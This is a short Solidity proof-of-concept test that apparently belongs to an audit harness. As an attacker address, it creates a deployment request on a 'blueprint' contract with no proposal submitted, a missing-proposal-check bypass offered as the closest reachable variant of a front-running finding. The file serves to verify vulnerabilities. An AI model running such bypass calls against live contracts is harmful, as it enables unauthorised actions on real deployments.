// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_128_L03_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address attacker = address(0xB0B);
        _attacker(attacker);

        // Closest reachable variant: all public deployment entry points call setProjectId
        // (newProject modifier), so a second account cannot submit a deployment for an
        // already-existing project. Instead, demonstrate that a deployment request can be
        // created with NO proposal ever having been submitted (missing proposal check).
        bytes32 pid = bytes32(uint256(0x1234));
        bytes memory data = abi.encodeWithSelector(
            blueprint.createProjectIDAndPrivateDeploymentRequest.selector,
            pid,
            "base64Proposal",
            address(0xBEEF),
            "serverURL"
        );
        bool ok = _bypass("deploymentWithoutProposal", address(blueprint), data);
        assertTrue(ok, "bypass failed");
    }
}
